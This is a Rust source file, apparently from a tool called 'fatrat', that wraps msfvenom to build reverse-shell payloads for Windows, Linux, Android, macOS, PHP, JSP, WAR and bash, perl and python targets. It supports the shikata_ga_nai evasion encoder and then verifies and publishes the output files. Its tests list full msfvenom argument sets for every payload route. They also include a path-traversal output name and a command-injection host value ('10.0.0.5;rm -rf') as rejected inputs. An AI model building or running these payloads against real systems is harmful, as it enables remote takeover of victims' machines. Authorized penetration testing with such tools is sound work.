use std::ffi::OsString;
use std::io;
use std::path::{Path, PathBuf};

use serde::Serialize;
use serde_json::{json, Value};

use crate::config::RunContext;
use crate::error::{redact, FatratError};
use crate::exec;
use crate::spec::PayloadSpec;
use crate::tools;
use crate::verify::{self, ArtifactKind};

pub const DEP: &str = "msfvenom";

#[derive(Debug, Serialize)]
pub struct Artifact {
    pub path: PathBuf,
    pub kind: ArtifactKind,
    pub argv: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

impl Artifact {
    pub fn to_json(&self) -> Value {
        json!({
            "artifact": {
                "path": self.path,
                "kind": self.kind,
                "bytes": self.bytes,
                "sha256": self.sha256,
            },
            "argv": self.argv,
        })
    }
}

pub fn out_name(spec: &PayloadSpec) -> String {
    spec.out.clone().unwrap_or_else(|| spec.route.default_out())
}

pub fn to_argv(spec: &PayloadSpec) -> Result<Vec<OsString>, FatratError> {
    spec.validate()?;
    let route = spec.route.table();
    let mut argv: Vec<OsString> = vec!["-p".into(), route.payload.into()];
    if let Some(arch) = route.arch {
        argv.extend(["-a".into(), arch.into()]);
    }
    argv.push(format!("LHOST={}", spec.lhost).into());
    argv.push(format!("LPORT={}", spec.lport).into());
    if let Some(encoder) = spec.encoder {
        argv.extend(["-e".into(), encoder.msf_name().into()]);
    }
    argv.extend([
        "-f".into(),
        route.format.into(),
        "-o".into(),
        out_name(spec).into(),
    ]);
    Ok(argv)
}

pub async fn generate(
    ctx: &RunContext,
    spec: &PayloadSpec,
    dry_run: bool,
) -> Result<Artifact, FatratError> {
    let tool = tools::find(DEP)?;
    let bin = tool.resolve(ctx)?;
    let args = to_argv(spec)?;
    let kind = spec.route.table().kind;
    let path = ctx.out_dir.join(out_name(spec));
    let argv: Vec<String> = std::iter::once(bin.clone().into_os_string())
        .chain(args.iter().cloned())
        .map(|arg| redact(&arg.to_string_lossy()))
        .collect();
    if dry_run {
        return Ok(Artifact {
            path,
            kind,
            argv,
            bytes: None,
            sha256: None,
        });
    }
    exec::run(ctx, tool, &args).await?.checked()?;
    let staged = ctx.tempdir.path().join(out_name(spec));
    let verified = verify::verify_or_retain(ctx, &staged, kind)?;
    publish(&ctx.tempdir.path().join(out_name(spec)), &path)?;
    Ok(Artifact {
        path,
        kind,
        argv,
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

fn publish(staged: &Path, final_path: &Path) -> io::Result<()> {
    let name = final_path.file_name().unwrap_or_default();
    let tmp = final_path.with_file_name(format!(".{}.thetustrat-partial", name.to_string_lossy()));
    if let Err(e) = std::fs::rename(staged, &tmp) {
        if e.kind() != io::ErrorKind::CrossesDevices {
            return Err(e);
        }
        std::fs::copy(staged, &tmp)?;
    }
    std::fs::rename(&tmp, final_path)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn strings(argv: Vec<OsString>) -> Vec<String> {
        argv.iter()
            .map(|a| a.to_string_lossy().into_owned())
            .collect()
    }

    fn spec(route: crate::spec::RouteId, lhost: &str, lport: u16) -> PayloadSpec {
        PayloadSpec {
            route,
            lhost: lhost.parse().unwrap(),
            lport,
            encoder: None,
            out: None,
        }
    }

    #[test]
    fn golden_argv_per_route() {
        use crate::spec::RouteId::*;
        let cases: [(crate::spec::RouteId, &[&str]); 11] = [
            (
                WindowsX64Exe,
                &[
                    "-p",
                    "windows/x64/meterpreter/reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "exe",
                    "-o",
                    "windows_x64_exe.exe",
                ],
            ),
            (
                WindowsX86Exe,
                &[
                    "-p",
                    "windows/meterpreter/reverse_tcp",
                    "-a",
                    "x86",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "exe",
                    "-o",
                    "windows_x86_exe.exe",
                ],
            ),
            (
                LinuxX64Elf,
                &[
                    "-p",
                    "linux/x64/shell_reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "elf",
                    "-o",
                    "linux_x64_elf.elf",
                ],
            ),
            (
                AndroidApkRaw,
                &[
                    "-p",
                    "android/meterpreter/reverse_tcp",
                    "-a",
                    "dalvik",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "android_apk_raw.jar",
                ],
            ),
            (
                OsxMacho,
                &[
                    "-p",
                    "osx/x64/shell_reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "macho",
                    "-o",
                    "osx_macho.macho",
                ],
            ),
            (
                WebPhp,
                &[
                    "-p",
                    "php/meterpreter/reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "php",
                    "-o",
                    "web_php.php",
                ],
            ),
            (
                WebJsp,
                &[
                    "-p",
                    "java/jsp_shell_reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "web_jsp.jsp",
                ],
            ),
            (
                WebWar,
                &[
                    "-p",
                    "java/jsp_shell_reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "war",
                    "-o",
                    "web_war.war",
                ],
            ),
            (
                CmdSh,
                &[
                    "-p",
                    "cmd/unix/reverse_bash",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_sh.sh",
                ],
            ),
            (
                CmdPl,
                &[
                    "-p",
                    "cmd/unix/reverse_perl",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_pl.pl",
                ],
            ),
            (
                CmdPy,
                &[
                    "-p",
                    "cmd/unix/reverse_python",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_py.py",
                ],
            ),
        ];
        for (route, expected) in cases {
            assert_eq!(
                strings(to_argv(&spec(route, "10.0.0.5", 4444)).unwrap()),
                expected,
                "{route:?}"
            );
        }
    }

    #[test]
    fn encoder_host_and_custom_out_only_change_their_slots() {
        let mut s = spec(crate::spec::RouteId::CmdSh, "host.example", 1);
        assert_eq!(
            strings(to_argv(&s).unwrap()),
            [
                "-p",
                "cmd/unix/reverse_bash",
                "LHOST=host.example",
                "LPORT=1",
                "-f",
                "raw",
                "-o",
                "cmd_sh.sh"
            ]
        );
        s.encoder = Some(crate::spec::Encoder::ShikataGaNai);
        s.out = Some("custom.sh".into());
        assert_eq!(
            strings(to_argv(&s).unwrap()),
            [
                "-p",
                "cmd/unix/reverse_bash",
                "LHOST=host.example",
                "LPORT=1",
                "-e",
                "x86/shikata_ga_nai",
                "-f",
                "raw",
                "-o",
                "custom.sh"
            ]
        );
    }

    #[test]
    fn to_argv_refuses_invalid_specs() {
        let mut s = spec(crate::spec::RouteId::CmdSh, "10.0.0.5", 4444);
        s.out = Some("../evil".into());
        assert!(matches!(to_argv(&s), Err(FatratError::Spec { ref field, .. }) if field == "/out"));
        s.out = None;
        s.lport = 0;
        assert!(to_argv(&s).is_err());
        assert!(to_argv(&spec(crate::spec::RouteId::CmdSh, "10.0.0.5;rm -rf", 4444)).is_err());
    }
}
